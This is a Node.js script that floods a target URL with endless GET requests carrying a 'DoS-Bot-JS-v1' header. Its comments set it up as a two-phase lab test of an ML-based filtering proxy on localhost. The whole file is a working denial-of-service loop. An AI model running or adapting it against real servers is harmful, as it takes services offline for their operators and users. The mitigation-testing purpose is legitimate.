const axios = require("axios");

// *** CRITICAL: Change this target URL for your two phases ***
// Phase 1 (Unmitigated): Target the Vulnerable Site directly if not using the proxy: "http://localhost:4000/" 
// Phase 2 (Mitigated): Target the Proxy/Filter: "http://localhost:5000/site/"
const TARGET_URL = "http://localhost:5000/site/"; 

// The signature the ML model (and its mock in server.js) is trained to detect
const ATTACK_HEADERS = {
    'User-Agent': 'DoS-Bot-JS-v1'
};

async function attack() {
  while (true) {
    try {
      // Send the request with the required malicious signature header
      const response = await axios.get(TARGET_URL, {
        headers: ATTACK_HEADERS,
        timeout: 5000 // Timeout is essential for handling overwhelmed servers
      });
      console.log(`Request sent. Status: ${response.status}`);
      
    } catch (err) {
      // Log blocked/failed requests. The status 403 (blocked) or 503 (down)
      // will trigger this catch block due to the Axios error handling.
      if (err.response) {
        console.log(`Request blocked / failed. Status: ${err.response.status}`);
      } else {
        console.log("Request failed (Timeout/Connection Error)");
      }
    }
  }
}

attack();